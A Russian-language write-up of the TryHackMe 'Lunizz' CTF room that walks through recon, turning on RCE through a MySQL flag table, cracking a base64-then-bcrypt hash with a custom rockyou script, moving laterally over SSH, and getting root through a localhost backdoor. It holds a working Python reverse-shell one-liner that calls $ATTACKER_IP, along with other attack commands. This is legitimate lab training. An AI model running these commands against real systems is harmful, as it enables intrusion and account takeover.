# TryHackMe — Lunizz CTF

**Платформа:** TryHackMe  
**Сложность:** Medium  
**Дата:** 2026-12-04  
**Векторы:** MySQL misconfiguration → RCE → bcrypt-кряк → lateral movement → root backdoor

## TL;DR

- **Recon:** порты 22 (SSH), 80 (Apache), 3306 (MySQL), 4444 (custom base64 challenge), 5000 (OpenSSH 5.1), 33060 (mysqlx).
- **Foothold:** `gobuster`/`ffuf` → `/whatever` + `instructions.txt` с дефолтными кредами MySQL → меняем `run=0` → `run=1` в таблице `runcheck` → RCE на `/whatever` → шелл `www-data`.
- **Lateral:** `/proct/pass/bcrypt_encryption.py` с хэшем → пароль сначала кодируется в Base64, потом bcrypt → кряк через `rockyou.txt` → SSH как `adam` → подсказка в `.archive` → SSH как `mason` → user-флаг.
- **PrivEsc:** локальный `localhost:8080` («Mason's Root Backdoor») → POST со сменой пароля root → `su root` → root-флаг.

## 1. Recon

Полное сканирование портов:

```bash
nmap -sC -sV -p- -T4 -oA lunizz_scan $TARGET_IP
```

Результат:

```
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux)
80/tcp    open  http    Apache httpd 2.4.41 ((Ubuntu))
3306/tcp  open  mysql   MySQL 8.0.42-0ubuntu0.20.04.1
4444/tcp  open  krb524?
| fingerprint-strings: 
|   GetRequest: 
|     Can you decode this for me?
|     ZXh0cmVtZXNlY3VyZXJvb3RwYXNzd29yZA==
|     Wrong Password
|   SSLSessionReq: 
|     Can you decode this for me?
|_    ZXh0cmVtZWhhcmRyb290cGFzc3dvcmQ=
5000/tcp  open  upnp?
| fingerprint-strings: 
|   NULL: 
|     OpenSSH 5.1
|_    Unable to load config info from /usr/local/ssl/openssl.cnf
33060/tcp open  mysqlx  MySQL X protocol listener
```

**Что вижу:** открыты SSH, HTTP, MySQL и два «странных» порта. Порт 4444 отдаёт base64-строки — это мини-задача на декодирование. Порт 5000 выдаёт версию `OpenSSH 5.1`, что странно для Ubuntu 20.04 — возможно, это приманка или отдельный сервис.

**Декодирую base64 с порта 4444** (зацепка на будущее):

```bash
echo "ZXh0cmVtZXNlY3VyZXJvb3RwYXNzd29yZA==" | base64 -d
# extremesecurerootpassword

echo "ZXh0cmVtZWhhcmRyb290cGFzc3dvcmQ=" | base64 -d
# extremehardrootpassword
```

**Почему:** base64-строки с намёком на «rootpassword» — вероятные кандидаты для последующей эскалации. Записываю в журнал.

## 2. Enumeration веб-приложения

Бручу директории:

```bash
gobuster dir -u http://$TARGET_IP/ \
  -w /usr/share/wordlists/dirb/common.txt \
  -b 403,404 -t 50
```

Находит:

```
hidden              (Status: 301)
whatever            (Status: 301)
```

Дальше — `ffuf` по найденным директориям:

```bash
ffuf -u http://$TARGET_IP/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

Находит `instructions.txt` с дефолтными кредами MySQL.

**Почему:** `/whatever` — частая точка RCE, но команды не выполняются. `/hidden` пустой. `instructions.txt` — джекпот: креды для MySQL.

## 3. Foothold: MySQL → RCE

Подключаюсь к базе с найденными кредами:

```bash
mysql -h $TARGET_IP -u $USER -p
```

Изучаю:

```sql
SHOW DATABASES;
USE runornot;
SHOW TABLES;
SELECT * FROM runcheck;
```

Вижу таблицу `runcheck` с одной колонкой `run = 0`. **Меняю на `1`:**

```sql
UPDATE runcheck SET run = 1;
```

Теперь `/whatever` выполняет команды. Проверяю:

```bash
curl "http://$TARGET_IP/whatever?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Почему:** приложение читает флаг из БД и по нему решает, разрешать ли выполнение команд. `run=0` → выключено, `run=1` → включено. Классическая misconfiguration.

Ставлю листенер и получаю реверс-шелл:

```bash
nc -lvnp 4444
```

```bash
# в /whatever через cmd=
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("$ATTACKER_IP",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
```

Стабилизирую TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

## 4. Lateral Movement: `www-data` → `adam` → `mason`

В шелле нахожу интересную директорию `/proct/pass`:

```bash
ls -la /proct/pass/
cat /proct/pass/bcrypt_encryption.py
```

В файле — хэш и логика: **пароль сначала кодируется в Base64, затем хэшируется bcrypt**. Это ключевой нюанс — обычный `hashcat -m 3200` не сработает, потому что в bcrypt уходит не сырой пароль, а его base64-обёртка.

Пишу скрипт для кряка:

```python
import bcrypt
import base64

stored_hash = <HASH>
rockyou_path = "/usr/share/wordlists/rockyou.txt"

with open(rockyou_path, 'r', encoding='latin-1') as f:
    for line in f:
        password = line.strip()
        # Кодируем кандидата в Base64, как это делает оригинальный скрипт
        b64_password = base64.b64encode(password.encode('ascii'))
        if bcrypt.checkpw(b64_password, stored_hash):
            print(f"[+] Пароль найден: {password}")
            break
    else:
        print("[-] Пароль не найден в rockyou.txt")
```

Находит пароль `adam`. Подключаюсь по SSH:

```bash
ssh adam@$TARGET_IP
```

**Почему:** разработчик допустил ошибку — base64 не является слоем шифрования, а лишь кодировкой. Комбинация «base64 + bcrypt» не усиливает стойкость, но **ломает** стандартные инструменты кряка, которые хэшируют сырой пароль. Приходится писать кастомный скрипт под логику приложения.

В домашней директории `adam` нахожу скрытую папку:

```bash
ls -la /home/adam/Desktop/.archive/
cat /home/adam/Desktop/.archive/to_my_best_friend_adam.txt
```

В файле — ссылка на Google Maps с подсказкой пароля для `mason`. Логинюсь:

```bash
ssh mason@$TARGET_IP
cat /home/mason/user.txt
```

## 5. Privilege Escalation: `mason` → `root`

Проверяю локально слушающиеся порты:

```bash
ss -tlnp
```

Вижу `localhost:8080` — доступен только изнутри машины. Проверяю, что это:

```bash
curl http://localhost:8080/
```

Страница «Mason's Root Backdoor» с описанием доступных команд. Одна из них — смена пароля root. Меняю пароль root на пароль пользователя `mason`:

```bash
curl http://localhost:8080/ -X POST -d "password=<mason_pass>&cmdtype=passwd"
```

Переключаюсь на root:

```bash
su root
# вводим пароль mason
cat /root/root.txt
```

**Почему:** сервис на `localhost:8080` — это «root backdoor», который принимает команды через POST. Поскольку он слушает только localhost, снаружи его не видно, но после получения шелла на машине он становится доступен. `cmdtype=passwd` — команда смены пароля root. Это классический пример **misconfiguration внутреннего сервиса**, который не должен существовать в проде.

## 6. Выводы и паттерны

- **MySQL в открытом доступе + дефолтные креды + таблица-переключатель (`runcheck.run`)** → прямая дорога к RCE. Если вижу открытый MySQL, первым делом проверяю дефолтные креды и таблицы с флагами/настройками.
- **`base64` + `bcrypt`** — не «двойное шифрование», а **логическая ошибка**. Стандартные крякеры не сработают, нужен кастомный скрипт под конкретную логику приложения. Всегда читать исходники, если они доступны.
- **Скрытые директории в домашних папках** (`.archive`, `.git`, `.backup`) — частый источник подсказок и кредов. Всегда `ls -la` после получения нового пользователя.
- **`ss -tlnp`** — обязательный шаг при PrivEsc. Локальные сервисы (`127.0.0.1:...`) часто содержат «backdoor»-функционал, недоступный снаружи.
- **Backdoor-сервис на localhost** с `cmdtype=passwd` — пример **опасной функциональности**, которую разработчик оставил для «удобства» и которая снимает всю защиту.
- **Base64 на порту 4444** в nmap-выводе — это отдельная мини-задача. Даже если не пригодилась напрямую, декодирование даёт кандидатов в пароли и подсказки. Записывать всегда.
